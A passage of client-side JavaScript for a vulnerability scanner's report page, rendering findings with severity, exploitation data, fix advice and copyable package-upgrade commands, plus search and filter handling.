      // npm install would add a second copy of a package others need.
      case "npm": return (r.needed_by || []).length ? plain("npm update " + p, p) : plain("npm install " + p + "@" + v, p, v);
      case "python": return plain("pip install '" + p + ">=" + v + "'", p, v);
      case "rust": return plain("cargo update -p " + p + " --precise " + v, p, v);
      case "ruby": return plain("bundle update " + p, p);
      case "php": return plain("composer require " + p + ":^" + v, p, v);
      // Distribution commands run unattended in a Containerfile: -y, and the
      // package lists a container image ships without. dnf fetches its own.
      case "rpm": return /^FEDORA-/.test(r.advisory || "") ? plain("dnf upgrade -y --advisory=" + r.advisory, r.advisory) : plain("dnf upgrade -y " + all, ...names);
      case "deb": return plain("apt-get update && apt-get install -y --only-upgrade " + all, ...names);
      case "apk": return plain("apk upgrade --no-cache " + all, ...names);
    }
    return "";
  }

  function command(text) {
    const b = el("button", { class: "copy", title: "Copy the command", text: "Copy" });
    b.addEventListener("click", (e) => {
      e.stopPropagation();
      const done = () => { b.textContent = "Copied"; setTimeout(() => { b.textContent = "Copy"; }, 1500); };
      if (navigator.clipboard) navigator.clipboard.writeText(text).then(done, () => {});
    });
    return el("div", { class: "cmd" }, el("code", { text: text }), b);
  }

  // A vulnerability id the search box looks up when no row has it.
  const VULN_ID = /^(CVE-\d{4}-\d{4,}|GHSA(-[0-9a-z]{4}){3}|GO-\d{4}-\d{4,}|PYSEC-\d{4}-\d+|RUSTSEC-\d{4}-\d{4,})$/i;

  // canonicalID writes an id as the data does: a GitHub advisory in lower
  // case after its prefix, the others in capitals.
  function canonicalID(id) {
    return /^ghsa-/i.test(id) ? "GHSA-" + id.slice(5).toLowerCase() : id.toUpperCase();
  }

  // shellWord quotes a target for a shell unless it is a plain word or
  // path: an image pattern holds a *.
  function shellWord(w) {
    return /^[A-Za-z0-9@.\/][A-Za-z0-9._+:@\/~-]*$/.test(w) ? w : "'" + w.replace(/'/g, "'\\''") + "'";
  }

  // explainCommands give the commands that say whether id affects what the
  // page shows, and why: one for each side of a comparison, whose images
  // share their names. A report has no targets: vsec explain then checks
  // every saved inventory, the release's among them.
  function explainCommands(id) {
    const targets = D.targets || [];
    const one = (ts) => command(["vsec", "explain", id, ...ts.map(shellWord)].join(" "));
    return DIFF ? targets.map((t) => one([t])) : [one(targets)];
  }

  // unpackLookup unpacks the scan's answers for a search, once, when the
  // first search needs them: compressed, they take a tenth of the page.
  let unpacked = null;
  function unpackLookup() {
    if (!unpacked) {
      const bytes = Uint8Array.from(atob(D.lookup), (c) => c.charCodeAt(0));
      unpacked = new Response(new Blob([bytes]).stream().pipeThrough(new DecompressionStream("gzip"))).json();
    }
    return unpacked;
  }

  const LOOKUP_VERDICTS = [["set aside", "In the affected range, but set aside"], ["cannot tell", "Cannot tell"], ["fixed", "Outside the affected range"]];
  const MAX_PLACES = 8;

  // placeList lists places as vsec explain does: all of them where the
  // vulnerability counts, otherwise the first few and how many more.
  function placeList(names, all) {
    const unit = D.unit || "places";
    if (all || names.length <= MAX_PLACES) return "in " + names.join(", ");
    return "in " + names.slice(0, MAX_PLACES).join(", ") + " and " + plural(names.length - MAX_PLACES, "other " + unit.replace(/s$/, ""), "other " + unit);
  }

  // aboutVuln says what the vulnerability v of the scan's answers is: its
  // severity and who rated it, its score, what an attack does and needs, its
  // description, and the page that explains it.
  function aboutVuln(v) {
    const x = v.details || {}, out = [];
    const known = v.severity && v.severity !== "unknown";
    if (known || x.cvss_score) {
      const from = cvssFrom(x.cvss_source);
      out.push(el("p", { class: "about" }, known ? pill(v.severity) : null, known && v.severity_from ? " rated by " + v.severity_from : "",
        x.cvss_score ? (known ? " · " : "") + "CVSS " + x.cvss_score.toFixed(1) + (from && from !== v.severity_from ? " from " + from : "") : "",
        x.cia ? " · " + impactText(x.cia) : "",
        x.access ? " · " + [x.access, ...(x.conditions || [])].join(", ") : ""));
    } else if (v.severity) {
      out.push(el("p", { class: "muted about", text: "Severity unknown: no source of the data rates it yet" }));
    }
    if (x.description || v.url) {
      out.push(el("p", { class: "about desc" }, x.description ? x.description + " " : "", v.url ? extLink(v.url, "Read more at " + siteOf(v.url)) : null));
    }
    return out;
  }

  // lookupAnswer says why id is no row of the page, as vsec explain says it:
  // the package versions its records name in each place and what decided
  // each, from the scan's answers l.
  function lookupAnswer(id, l) {
    const unit = D.unit || "places", one = unit.replace(/s$/, "");
    const v = l.vulns.find((x) => x.ids.some((i) => i.toUpperCase() === id.toUpperCase()));
    if (!v) {
      return [el("b", { text: "No package found here is named by " + id }),
        el("p", { text: "No record of the vulnerability data of " + l.data + " names " + id + " for a package these " + unit + " ship, at any version. " +
          "The data may name it for other packages only, or not know it yet. vsec explain tells which, and lists what the data names:" }),
        ...explainCommands(id), ...thirdPartyNote(l)];
    }
    const out = [];
    const aside = new Set(v.entries.filter((e) => e.verdict === "set aside").flatMap((e) => e.places));
    const undecided = new Set(v.entries.filter((e) => e.verdict === "cannot tell").flatMap((e) => e.places));
    const named = new Set(v.entries.flatMap((e) => e.places));
    const others = v.ids.filter((i) => i.toUpperCase() !== id.toUpperCase());
    out.push(el("b", { class: undecided.size && !aside.size ? "warn" : null,
      text: aside.size ? id + " is in the affected range in " + plural(aside.size, one, unit) + ", but a rule kept it out of the findings"
        : undecided.size ? "vsec cannot tell whether " + id + " affects " + plural(undecided.size, one, unit) + ": someone names it for a package they ship, but no data gives versions to compare"
          : id + " affects none of " + plural(l.places.length, one, unit) }));
    if (others.length) out.push(el("p", { class: "muted", text: "also " + others.join(", ") }));
    out.push(...aboutVuln(v));
    for (const [verdict, title] of LOOKUP_VERDICTS) {
      const entries = v.entries.filter((e) => e.verdict === verdict);
      if (!entries.length) continue;
      const places = new Set(entries.flatMap((e) => e.places));
      out.push(el("h3", { text: title + " · " + plural(places.size, one, unit) }));
      for (const e of entries) {
        out.push(el("div", { class: "entry" },
          el("p", { class: "pkg", text: e.packages.join(", ") + " " + e.version }),
          ...e.lines.map((line) => el("p", null, ...linked(line))),
          el("p", { class: "muted", text: placeList(e.places.map((i) => l.places[i]).sort(), verdict !== "fixed") })));
      }
    }
    const clear = l.places.filter((_, i) => !named.has(i));
    if (clear.length) {
      out.push(el("h3", { text: "No package its records name · " + plural(clear.length, one, unit) }),
        el("div", { class: "entry" }, el("p", { class: "muted", text: placeList(clear, false) })));
    }
    if (!aside.size && !undecided.size) out.push(...thirdPartyNote(l));
    out.push(el("p", { class: "muted", text: "From the vulnerability data of " + l.data + ". vsec explain gives the same answer, with what the data names for other distributions and NVD's ranges:" }),
      ...explainCommands(id));
    return out;
  }

  // thirdPartyNote qualifies an all-clear for places with RPMs their
  // distribution did not build: only what vsec found inside them is
  // checked, as the Scanned section lists.
  function thirdPartyNote(l) {
    if (!l.third_party) return [];
    const text = (l.unsure ? "But " : "Note: ") + l.third_party + ". The Scanned section lists what vsec found inside.";
    return [el("p", { class: l.unsure ? "warn" : "muted", text })];
  }

  // renderLookup answers a search for a vulnerability id that no row shows:
  // the filters hide its rows, or it is no finding here, and the page says
  // why from the scan's answers, or names the command that does.
  function renderLookup(shown) {
    const box = $("lookup"), q = state.q;
    box.hidden = true;
    if (shown || !VULN_ID.test(q)) return;
    const id = canonicalID(q);
    const hidden = rows.filter((r) => r.ids.some((i) => i.toUpperCase() === id));
    if (hidden.length) {
      $("empty").replaceChildren(el("b", { text: "No findings match these filters" }),
        id + " has " + plural(hidden.length, "row", "rows") + " that the other filters hide. Clear the filters to see them.");
      return;
    }
    const show = (kids) => {
      if (state.q !== q) return;
      $("empty").hidden = true;
      box.replaceChildren(...kids);
      box.hidden = false;
    };
    const explainOnly = () => [el("b", { text: "No row names " + id }),
      el("p", { text: "The page lists findings only. vsec explain says whether " + id + " affects " + (DIFF ? "A or B" : "these " + (D.unit || "places")) + ", and why:" }),
      ...explainCommands(id)];
    if (!D.lookup) return show(explainOnly());
    unpackLookup().then((l) => show(lookupAnswer(id, l)), () => show(explainOnly()));
  }

  // fixAdvice says how to fix the row's vulnerability, or what to do without a fix.
  function fixAdvice(r) {
    const out = [];
    if (r.change === "fixed") return [el("p", { text: "Nothing to do: B no longer has it (" + r.versions + (r.note ? ", " + r.note : "") + ")." })];
    if (r.state === "not-shipped") return [el("p", { text: "Nothing to do: the package is used only for tests, development or the build, and is not shipped." })];
    if (r.state !== "open") return [el("p", { text: "Nothing to do: " + r.status + "." })];
    if (r.fix_to) {
      const how = {
        rebuild: "Install the distribution's update:",
        patch: "Upgrade to the patch release:",
        minor: "Upgrade to the newer minor version:",
        major: "Upgrade to the next major version; callers may need changes:",
      }[r.fix_route] || "Upgrade:";
      const what = r.ecosystem === "go-stdlib" ? ["Build the binaries with Go ", el("code", { text: r.fix_to.replace(/^go/, "") }), " or later."]
        : [how + " ", el("code", { text: r.package + " " + r.fix_to })];
      out.push(el("p", null, ...what, r.advisory ? [" (", link(r.advisory), ")"] : null,
        r.fix_date ? el("span", { class: "muted", text: " · released " + r.fix_date + ", " + daysAgo(r.fix_date) }) : null));
      const held = r.held_by, cmd = held ? "" : fixCommand(r);
      if (held) out.push(el("p", { class: "note held", text: held.map((h) => h[0].toUpperCase() + h.slice(1)).join(". ") + ". Upgrade them together." }));
      if (cmd) out.push(command(cmd));
      if (!held && r.needed_by) out.push(el("p", { class: "note muted", text: "Needed by " + r.needed_by.join(", ") + "." }));
      if (r.fix_route === "rebuild") {
        out.push(el("p", { class: "note muted", text: "Run it in the Containerfile, or rebuild on the current base image, which usually has the update. " +
          "An image someone else builds, such as an upstream release tag, never changes: move to a newer tag." }));
      }
    } else if (r.status === "fix not released yet") {
      out.push(el("p", { text: "Fixed upstream in a commit that no release contains yet. Pin that commit, or wait for the release." }));
    } else if (r.no_distro_fix) {
      if (r.in_testing) {
        const [head, ...rest] = r.fix_outlook.split(": ");
        const others = r.no_distro_fix.split("; ").filter((part) => !part.includes(", in testing, "));
        out.push(el("p", null, el("b", { text: head + ": " }), ...linked(rest.join(": "))));
        if (others.length) out.push(el("p", null, ...linked(others.join("; ") + ".")));
      } else {
        out.push(el("p", null, el("b", { text: "No Fedora update for this release fixes it yet. " }),
          "Fedora's data names fixes only, so vsec concluded this: ", ...linked(r.no_distro_fix), ", and the installed upstream version is in NVD's affected range."));
        if (r.fix_outlook) out.push(el("p", null, ...linked(r.fix_outlook)));
      }
      out.push(el("p", { text: urgent(r) ? "Until a Fedora update ships the fix: mitigate it (keep untrusted input away from the vulnerable code, or turn the feature off), or accept the risk with a reason; the next scan after the update shows the fixed build."
        : "Watch for the Fedora update; the next scan after it shows the fixed build." }));
    } else {
      const wont = r.status.startsWith("won't");
      out.push(el("p", null, el("b", { text: wont ? "The vendor will not fix it. " : "No fixed version exists yet. " }),
        urgent(r) ? "Until one does: mitigate it (keep untrusted input away from the vulnerable code, or turn the feature off), replace " + r.package + ", or accept the risk with a reason."
          : "Watch for a fix, or accept the risk with a reason."));
      if (r.ecosystem === "go" && urgent(r) && SHELL_WORD.test(r.package)) out.push(el("p", { class: "muted", text: "A patched fork can replace the module in go.mod:" }), command("go mod edit -replace=" + r.package + "=<fork>@<version>"));
    }
    if (r.due) out.push(el("p", null, "Deadline " + r.due + " (" + dueText(r) + ")."));
    return out;
  }

  // whereTable lists where the vulnerability was found, with only the columns
  // that tell the locations apart or add something.
  function whereTable(r) {
    const fs = r.findings;
    const differ = (key) => new Set(fs.map((f) => f[key] || "")).size > 1;
    const cols = [
      ["Location", (f) => el("td", { text: locationLabel[f.location] || f.location })],
      fs.some((f) => f.exposure) ? ["Exposure", (f) => el("td", { class: f.exposure ? "exposure-" + f.exposure : "muted", text: EXPOSURE_LABEL[f.exposure] || "not set" })] : null,
      differ("package") ? ["Package", (f) => el("td", { text: f.package })] : null,
      ["Files", (f) => {
        const paths = (f.paths || []).filter((x) => !DB_PATH.test(x));
        return el("td", { class: "paths" + (paths.length ? "" : " muted"), text: paths.length ? paths.join("\n") : (f.paths || []).length ? "package database" : "" });
      }],
      fs.some((f) => f.id !== r.id) ? ["Id", (f) => el("td", { class: "mono", text: f.id })] : null,
      differ("status") ? ["Fix", (f) => el("td", { text: f.status })] : null,
      fs.some((f) => f.reachability) ? ["Code", (f) => el("td", { text: REACH[f.reachability] || "–" })] : null,
      ["Matched by", (f) => el("td", { text: (f.matchers || []).join(", ") + (f.data && f.data !== "advisory" ? " · " + (DATA_LABEL[f.data] || f.data) : "") })],
      fs.some((f) => f.first_seen) ? ["First seen", (f) => el("td", { text: f.first_seen || "" })] : null,
      fs.some((f) => f.due) ? ["Deadline", (f) => el("td", { text: f.due || "" })] : null,
    ].filter(Boolean);
    const table = el("table", { class: "sub" }, el("thead", null, el("tr", null, ...cols.map(([h]) => el("th", { text: h })))),
      el("tbody", null, ...fs.map((f) => el("tr", null, ...cols.map(([, cell]) => cell(f))))));
    const note = !fs.some((f) => f.exposure) && fs.some((f) => f.location !== "source")
      ? el("p", { class: "note muted", text: "Exposure not set: set [priority.exposure] in .vsec.toml to show whether the internet can reach the image." }) : null;
    return [table, note];
  }

  function section(title, ...kids) {
    return el("section", { class: "dsec" }, el("h3", { text: title }), ...kids);
  }

  function detailRow(r) {
    const x = r.details || {};
    const risk = el("dl", { class: "detail-grid" });
    const add = (term, ...value) => risk.append(el("dt", { text: term }), el("dd", null, ...value));
    const aff = r.affected || "unknown";
    add("Affected", el("b", { text: AFF_LABEL[aff] }), ", " + AFF_NOTE[aff], el("span", { class: "muted", text: " · " + AFF_HINT[aff] }));
    add("Severity", el("b", { text: SEV_LABEL[r.severity] }), r.severity_from ? ", rated by " + r.severity_from : "",
      scoreDisagrees(r) ? el("span", { class: "muted", text: " · " + (cvssFrom(x.cvss_source) || "CVSS") + " scores it " + x.cvss_score.toFixed(1) + ", " + scoreBand(x.cvss_score) }) : null);
    // The CVSS vector in words, once: what an attack does, then who can attack
    // and what else it needs. The row shows the same words, shortened.
    if (x.cia) add("Impact", el("b", { text: impactText(x.cia) }), el("span", { class: "muted", text: " · " + levelsText(x.cia) }));
    if (x.access) {
      add("Attack", el("b", { text: x.access }), ...(x.conditions || []).map((c) => el("span", { title: CONDITION_HINT[c] || "", text: ", " + c })),
        el("span", { class: "muted", text: " · " + (ACCESS_HINT[x.access] || "") }));
    }
    const source = cvssFrom(x.cvss_source);
    if (x.cvss) add("CVSS", el("b", { text: x.cvss_score ? x.cvss_score.toFixed(1) : "" }), " ", el("span", { class: "mono", text: x.cvss }), source ? el("span", { class: "muted", text: " · " + source }) : null);
    const exploited = [];
    if (r.kev) {
      exploited.push(el("b", { class: "ransom", text: "Known exploited" }), " (", extLink(KEV_URL, "CISA KEV"),
        x.kev_added ? " since " + x.kev_added : "", x.kev_due ? ", federal deadline " + x.kev_due : "", ")",
        x.ransomware ? el("b", { class: "ransom", text: " · used in ransomware" }) : "");
    }
    if (r.epss) {
      if (exploited.length) exploited.push(" · ");
      exploited.push("EPSS " + percent(r.epss) + " chance in the next 30 days" + (x.epss_percentile ? " (" + percentile(x.epss_percentile) + ")" : ""));
    }
    add("Exploitation", ...(exploited.length ? exploited : [el("span", { class: "muted", text: "No known exploitation; no EPSS score" })]));
    if (x.cwes && x.cwes.length) {
      add("Weakness", el("div", { class: "idlist" }, ...x.cwes.map((c) => {
        const m = /^CWE-(\d+)/.exec(c);
        return m ? extLink("https://cwe.mitre.org/data/definitions/" + m[1] + ".html", c) : el("span", { text: c });
      })));
    }
    if (x.status) add("CVE status", el("b", { text: x.status }), x.status === "disputed" ? ": the vendor or others dispute that this is a vulnerability" : "");
    add("References", el("div", { class: "idlist" }, ...r.ids.map((id) => link(id)), r.advisory && !r.ids.includes(r.advisory) ? link(r.advisory) : null));

    const body = el("div", { class: "detail-body" },
      x.description ? el("p", { class: "desc", text: x.description }) : null,
      el("div", { class: "detail-cols" }, section("Risk", risk), section("Fix", ...fixAdvice(r))),
      section("Where", ...whereTable(r)));
    return el("tr", { class: "detail" }, el("td", { colspan: "9" }, body));
  }

  function renderRows() {
    const shown = rows.filter((r) => passes(r)).sort(compare);
    const body = el("tbody");
    for (const r of shown) {
      const open = expanded.has(r.index);
      const head = el("div", { class: "vline" }, link(r.id, "vid"));
      if (r.ids.length > 1) head.append(el("span", { class: "more", title: r.ids.slice(1).join("\n"), text: "+" + (r.ids.length - 1) }));
      if (r.kev) head.append(el("span", { class: "badge kev", title: "In CISA's Known Exploited Vulnerabilities catalog" + (r.details.ransomware ? "; used in ransomware campaigns" : ""), text: r.details.ransomware ? "KEV · ransomware" : "KEV" }));
      if (r.details.status === "disputed") head.append(el("span", { class: "badge nvd", title: "The vendor or others dispute that this is a vulnerability", text: "disputed" }));
      if (r.nvd) head.append(el("span", { class: "badge nvd", title: "Matched by NVD data, which is less precise than advisories", text: "NVD" }));
      const vuln = el("td", { class: "vuln" }, head, r.title ? el("div", { class: "vtitle", title: r.details.description, text: r.title }) : null);
      const tr = el("tr", { class: "row" + (open ? " open-row" : "") + (r.state === "open" ? "" : " dim"), "aria-expanded": String(open),
        onclick: () => { open ? expanded.delete(r.index) : expanded.add(r.index); renderRows(); } },
      DIFF ? el("td", { class: "change" }, el("span", { class: "change-" + r.change, title: CHANGE_HINT[r.change], text: CHANGE_LABEL[r.change] })) : null,
      severityCell(r), vuln, impactCell(r), probCell(r),
      el("td", null, el("span", { class: "pkg", role: "button", title: "Show only " + r.package,
        onclick: (e) => { e.stopPropagation(); state.q = "package:" + r.package; saveHash(); render(); } }, breakable(r.package)),
      el("span", { class: "ver", title: DIFF ? "The package's versions in A → B" : null }, versionBreaks(DIFF ? r.versions : r.version)), el("span", { class: "eco", text: r.ecosystem }),
        r.note ? el("span", { class: "also", text: r.note }) : null,
        r.packages ? el("span", { class: "also", title: "Built from the same source package, and fixed by the same update", text: "also " + r.packages.join(", ") }) : null),
      affectedCell(r), fixCell(r), foundCell(r));
      body.append(tr);
      if (open) body.append(detailRow(r));
    }
    $("findings").tBodies[0].replaceWith(body);
    $("showing").textContent = shown.length === rows.length ? "Showing all " + plural(rows.length, "row", "rows") : "Showing " + fmt(shown.length) + " of " + plural(rows.length, "row", "rows");
    const d = defaults();
    $("reset").hidden = !(state.q || state.state !== d.state || state.prob.size !== PROB.length || state.sev.size !== SEV.length || state.aff.size !== AFF.length ||
      state.kind.size !== KINDS.length || state.eco.size !== ecosystems.length ||
      state.kev || state.overdue || state.fix || state.loc || state.change !== d.change);
    const empty = $("empty");
    empty.hidden = shown.length > 0;
    if (!shown.length) {
      const none = DIFF ? rows.length === 0 : D.counts.open === 0;
      const nothing = !none && !DIFF && state.state === "fixable" && D.counts.fixable === 0;
      empty.replaceChildren(el("b", { text: none ? "No open findings" : nothing ? "Nothing to fix now" : "No findings match these filters" }),
        none ? (DIFF ? "Neither A nor B has an open vulnerability." : "Nothing shipped has a known vulnerability.")
          : nothing ? "The open vulnerabilities have no fix yet: choose No fix yet to see them." : "Clear the filters to see every finding.");
    }
    renderLookup(shown.length);
  }

  function render() {
    holdPlace();
    if (!DIFF && ecoKey() !== summaryFor) renderScanSummary();
    renderRisk();
    renderControls();
    renderRows();
  }

  // holdPlace stretches the findings panel to the bottom of the window before
  // a filter changes the table. Otherwise a shorter table ends the page above
  // it, the browser scrolls up to the new end, and the chips move away from
  // the pointer.
  function holdPlace() {
    const panel = $("findings-panel");
    panel.style.minHeight = Math.max(0, innerHeight - panel.getBoundingClientRect().top) + "px";
  }

  // A comparison has a Change column first.
  if (DIFF) {
    const th = el("th", { class: "col-change", title: "What B did to it: fixed, new, or still open", text: "Change" });
    th.dataset.sort = "change";
    $("findings").tHead.rows[0].prepend(th);
  }

  $("q").addEventListener("input", () => { state.q = $("q").value.trim(); saveHash(); render(); });
  $("q").addEventListener("keydown", (e) => { if (e.key === "Escape") { $("q").value = ""; state.q = ""; saveHash(); render(); $("q").blur(); } });
  $("kev").addEventListener("click", changed(() => { state.kev = !state.kev; }));
  $("overdue").addEventListener("click", changed(() => { state.overdue = !state.overdue; }));
  $("fix").addEventListener("change", changed(() => { state.fix = $("fix").value; }));
  $("location").addEventListener("change", changed(() => { state.loc = $("location").value; }));
  $("reset").addEventListener("click", changed(() => { const s = defaults(); s.sort = state.sort; s.dir = state.dir; state = s; }));
  for (const th of document.querySelectorAll("#findings th")) {
    th.addEventListener("click", changed(() => {
      const k = th.dataset.sort;
      if (state.sort === k) state.dir = -state.dir;
      else { state.sort = k; state.dir = ["severity", "impact", "affected", "found", "epss", "change"].includes(k) ? -1 : 1; }
    }));
  }
  document.addEventListener("keydown", (e) => {
    if (e.key === "/" && !["INPUT", "SELECT", "TEXTAREA"].includes(document.activeElement.tagName) && !e.ctrlKey && !e.metaKey) {
      e.preventDefault();
      $("q").focus();
    }
  });
  window.addEventListener("hashchange", () => { loadHash(); render(); });

  // Found in is left out when the header names the only location.
  $("findings").classList.toggle("no-found", !rows.some((r) => foundCount(r)));

  loadHash();
  // --ecosystem opens the page with those ecosystems selected; a link with
  // filters of its own, or Clear filters, shows the others.
  if (!location.hash && D.ecosystems) {
    state.eco = new Set(ecosystems.filter((e) => D.ecosystems.includes(e)));
    saveHash();
  }
  renderStatic();
  renderRisk();
  renderControls();
  renderRows();
})();
